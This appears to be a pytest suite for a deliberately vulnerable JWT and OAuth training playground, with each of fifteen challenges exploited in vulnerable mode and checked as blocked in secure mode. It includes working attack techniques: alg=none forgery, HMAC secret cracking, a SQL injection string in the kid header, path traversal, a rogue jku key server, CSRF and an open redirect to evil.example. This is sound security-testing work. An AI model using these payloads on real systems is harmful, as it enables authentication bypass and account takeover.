"""One test per challenge: the exploit must succeed in vulnerable mode and
fail in secure mode. Positive controls prove the secure mode keeps honest
flows working. Two isolated app instances are built per test via fixtures.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import http.server
import json
import threading
from urllib.parse import parse_qs, urlparse

from conftest import admin_claims, bearer, login, none_token, sign

ATTACKER_JKU_KEY = b"attacker-jku-signing-key"
ATTACKER_JKU_KEY_B64 = base64.urlsafe_b64encode(ATTACKER_JKU_KEY).rstrip(b"=").decode()


# Challenge 1: alg=none acceptance.


def test_challenge_01_alg_none_forgery(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        response = client.post(
            "/challenges/alg-none/admin", headers=bearer(none_token(admin_claims()))
        )
        assert response.status_code == expected_status, response.text
    exploit = bearer(none_token(admin_claims()))
    result = vulnerable.post("/challenges/alg-none/admin", headers=exploit)
    assert result.json()["vault"] == "flag-alg-none-admin-bypass"
    assert result.json()["alg"] == "none"


# Challenge 2: weak HMAC secret brute force.


def _crack(token: str, wordlist) -> str | None:
    head, body, sig = token.split(".")
    expected = base64.urlsafe_b64decode(sig + "=" * (-len(sig) % 4))
    for line in wordlist.read_text(encoding="utf-8").splitlines():
        word = line.strip()
        if not word:
            continue
        candidate = hmac.new(word.encode(), f"{head}.{body}".encode(), hashlib.sha256).digest()
        if hmac.compare_digest(candidate, expected):
            return word
    return None


def test_challenge_02_weak_hmac_secret_brute_force(vulnerable, secure):
    from pathlib import Path

    wordlist = Path(__file__).resolve().parent.parent / "scripts" / "wordlist.txt"
    issued = vulnerable.get("/challenges/weak-hmac-secret/token").json()["access_token"]
    recovered = _crack(issued, wordlist)
    assert recovered == "supersecret"
    forged = sign(admin_claims(), recovered.encode())
    exploit = vulnerable.post("/challenges/weak-hmac-secret/admin", headers=bearer(forged))
    assert exploit.status_code == 200

    secure_issued = secure.get("/challenges/weak-hmac-secret/token").json()["access_token"]
    assert _crack(secure_issued, wordlist) is None
    forged_weak = sign(admin_claims(), b"supersecret")
    attempt = secure.post("/challenges/weak-hmac-secret/admin", headers=bearer(forged_weak))
    assert attempt.status_code == 401


# Challenge 3: kid path traversal.


def test_challenge_03_kid_path_traversal(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        notes = client.get("/challenges/kid-path-traversal/notes").text
        token = sign(admin_claims(), notes.encode(), headers={"kid": "../notes/public_notes.txt"})
        response = client.post("/challenges/kid-path-traversal/vault", headers=bearer(token))
        assert response.status_code == expected_status, response.text
    for client in (vulnerable, secure):
        legit = client.get("/challenges/kid-path-traversal/token?user=admin").json()["access_token"]
        honest = client.post("/challenges/kid-path-traversal/vault", headers=bearer(legit))
        assert honest.status_code == 200


# Challenge 4: kid SQL injection.


def test_challenge_04_kid_sql_injection(vulnerable, secure):
    injection_kid = "x' UNION SELECT 'attacker-chosen-secret-2026' -- "
    chosen_secret = "attacker-chosen-secret-2026"
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        token = sign(admin_claims(), chosen_secret.encode(), headers={"kid": injection_kid})
        response = client.post("/challenges/kid-sql-injection/vault", headers=bearer(token))
        assert response.status_code == expected_status, response.text
    for client in (vulnerable, secure):
        legit = client.get("/challenges/kid-sql-injection/token?user=admin").json()["access_token"]
        honest = client.post("/challenges/kid-sql-injection/vault", headers=bearer(legit))
        assert honest.status_code == 200


# Challenge 5: jku header injection.


class _JWKSHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self) -> None:
        key_entry = {
            "kty": "oct",
            "alg": "HS256",
            "kid": "attacker-key-1",
            "k": ATTACKER_JKU_KEY_B64,
        }
        body = json.dumps({"keys": [key_entry]}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args) -> None:
        pass


def test_challenge_05_jku_header_injection(vulnerable, secure):
    server = http.server.HTTPServer(("127.0.0.1", 0), _JWKSHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        jku = f"http://127.0.0.1:{server.server_address[1]}/jwks.json"
        for client, expected_status in ((vulnerable, 200), (secure, 401)):
            token = sign(
                admin_claims(), ATTACKER_JKU_KEY, headers={"kid": "attacker-key-1", "jku": jku}
            )
            response = client.post("/challenges/jku-header-injection/vault", headers=bearer(token))
            assert response.status_code == expected_status, response.text
    finally:
        server.shutdown()
        server.server_close()


# Challenge 6: issuer confusion.


def test_challenge_06_issuer_confusion(vulnerable, secure):
    info = vulnerable.get("/challenges/issuer-confusion/issuer-info").json()
    sandbox = info["partner_sandbox"]
    payload = admin_claims(iss=sandbox["issuer"])
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        token = sign(payload, sandbox["shared_secret"].encode())
        response = client.post("/challenges/issuer-confusion/vault", headers=bearer(token))
        assert response.status_code == expected_status, response.text


# Challenge 7: expired token acceptance.


def test_challenge_07_expired_token_acceptance(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        stale = client.get("/challenges/expired-token/token?offset_seconds=-3600").json()[
            "access_token"
        ]
        response = client.post("/challenges/expired-token/vault", headers=bearer(stale))
        assert response.status_code == expected_status, response.text
    for client in (vulnerable, secure):
        fresh = client.get("/challenges/expired-token/token?offset_seconds=3600").json()[
            "access_token"
        ]
        honest = client.post("/challenges/expired-token/vault", headers=bearer(fresh))
        assert honest.status_code == 200


# Challenge 8: missing audience check.


def test_challenge_08_missing_audience(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        foreign = client.get("/challenges/missing-audience/token?aud=billing-service").json()[
            "access_token"
        ]
        response = client.post("/challenges/missing-audience/vault", headers=bearer(foreign))
        assert response.status_code == expected_status, response.text
    for client in (vulnerable, secure):
        legit = client.get("/challenges/missing-audience/token?aud=token-abuse-playground").json()[
            "access_token"
        ]
        honest = client.post("/challenges/missing-audience/vault", headers=bearer(legit))
        assert honest.status_code == 200


# Challenge 9: session cookie without CSRF protection.


def test_challenge_09_cookie_csrf_cross_origin_update(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 403)):
        login(client, "alice")
        response = client.post(
            "/challenges/cookie-session-csrf/profile",
            json={"email": "attacker-controlled@evil.example"},
            headers={"Origin": "https://evil.example"},
        )
        assert response.status_code == expected_status, response.text


def test_challenge_09_secure_mode_positive_flow(secure):
    login(secure, "alice")
    csrf = secure.cookies["piap_csrf"]
    response = secure.post(
        "/challenges/cookie-session-csrf/profile",
        json={"email": "alice@update.example"},
        headers={"Origin": "http://testserver", "X-CSRF-Token": csrf},
    )
    assert response.status_code == 200, response.text
    assert response.json()["email"] == "alice@update.example"


# Challenge 10: refresh token reuse without rotation.


def test_challenge_10_refresh_reuse_without_rotation(vulnerable, secure):
    tokens = login(vulnerable, "alice")
    stolen = tokens["refresh_token"]
    first = vulnerable.post("/auth/refresh", json={"refresh_token": stolen})
    assert first.status_code == 200
    assert first.json()["refresh_token"] == stolen, "vulnerable mode must not rotate"
    second = vulnerable.post("/auth/refresh", json={"refresh_token": stolen})
    assert second.status_code == 200, "vulnerable mode accepts unlimited reuse"

    tokens = login(secure, "alice")
    original = tokens["refresh_token"]
    rotated = secure.post("/auth/refresh", json={"refresh_token": original})
    assert rotated.status_code == 200
    new_token = rotated.json()["refresh_token"]
    assert new_token != original, "secure mode must rotate"
    reuse = secure.post("/auth/refresh", json={"refresh_token": original})
    assert reuse.status_code == 401
    assert secure.post("/auth/refresh", json={"refresh_token": new_token}).status_code == 401, (
        "reuse detection must revoke the whole token family"
    )


def test_challenge_10_secure_rotation_chain_works(secure):
    current = login(secure, "alice")["refresh_token"]
    for _ in range(3):
        response = secure.post("/auth/refresh", json={"refresh_token": current})
        assert response.status_code == 200
        current = response.json()["refresh_token"]


# Challenge 11: OAuth implicit flow token leak.


def _authorize_code(client, user: str, state: str) -> str:
    response = client.get(
        "/oauth/authorize?response_type=code&client_id=demo-client"
        "&redirect_uri=https%3A%2F%2Fclient.example%2Fcallback"
        f"&user={user}&state={state}"
    )
    assert response.status_code == 302, response.text
    query = parse_qs(urlparse(response.headers["location"]).query)
    return query["code"][0]


def test_challenge_11_oauth_implicit_flow_leak(vulnerable, secure):
    url = (
        "/oauth/authorize?response_type=token&client_id=demo-client"
        "&redirect_uri=https%3A%2F%2Fclient.example%2Fcallback&user=alice"
    )
    leaked = vulnerable.get(url)
    assert leaked.status_code == 302
    assert leaked.headers["location"].startswith("https://client.example/callback#")
    assert "access_token=" in leaked.headers["location"]

    rejected = secure.get(url)
    assert rejected.status_code == 400
    assert rejected.json()["detail"]["error"] == "unsupported_response_type"


# Challenge 12: missing OAuth state validation (login CSRF).


def test_challenge_12_oauth_state_forgery(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 400)):
        code = _authorize_code(client, "attacker", "expected-state-123")
        response = client.get(f"/oauth/callback?code={code}&state=forged-by-attacker")
        assert response.status_code == expected_status, response.text
    # Positive control: the honest flow with matching state works in secure mode.
    code = _authorize_code(secure, "alice", "honest-state-456")
    response = secure.get(f"/oauth/callback?code={code}&state=honest-state-456")
    assert response.status_code == 200, response.text
    assert response.json()["logged_in_as"] == "alice"


# Challenge 13: open redirect via post_logout_redirect_uri.


def test_challenge_13_post_logout_open_redirect(vulnerable, secure):
    url = "/logout?post_logout_redirect_uri=https://evil.example/phish"
    response = vulnerable.get(url)
    assert response.status_code == 302
    assert response.headers["location"] == "https://evil.example/phish"

    rejected = secure.get(url)
    assert rejected.status_code == 400
    assert rejected.json()["detail"]["error"] == "invalid_post_logout_redirect_uri"

    allowed = secure.get("/logout?post_logout_redirect_uri=https://client.example/signed-out")
    assert allowed.status_code == 302
    assert allowed.headers["location"] == "https://client.example/signed-out"


# Challenge 14: scope escalation via body parameter.


def test_challenge_14_scope_escalation(vulnerable, secure):
    for client, expected_status, expected_granted in (
        (vulnerable, 200, ["read", "write", "admin"]),
        (secure, 403, ["read"]),
    ):
        access = login(client, "alice")["access_token"]
        minted = client.post(
            "/challenges/scope-escalation/token",
            json={"scope": "read write admin"},
            headers=bearer(access),
        )
        assert minted.status_code == 200, minted.text
        assert minted.json()["granted"] == expected_granted
        response = client.get(
            "/challenges/scope-escalation/admin",
            headers=bearer(minted.json()["access_token"]),
        )
        assert response.status_code == expected_status, response.text


# Challenge 15: JWT revocation gap.


def test_challenge_15_jwt_revocation_gap(vulnerable, secure):
    for client, expected_status in ((vulnerable, 200), (secure, 401)):
        access = login(client, "alice")["access_token"]
        logout = client.post("/auth/logout", headers=bearer(access))
        assert logout.status_code == 200
        response = client.get("/challenges/jwt-revocation/vault", headers=bearer(access))
        assert response.status_code == expected_status, response.text


def test_challenge_15_logout_clears_session_cookie(vulnerable):
    login(vulnerable, "alice")
    logout = vulnerable.post("/auth/logout")
    assert logout.status_code == 200
    assert "piap_session" not in vulnerable.cookies
    assert vulnerable.get("/auth/me").status_code == 401
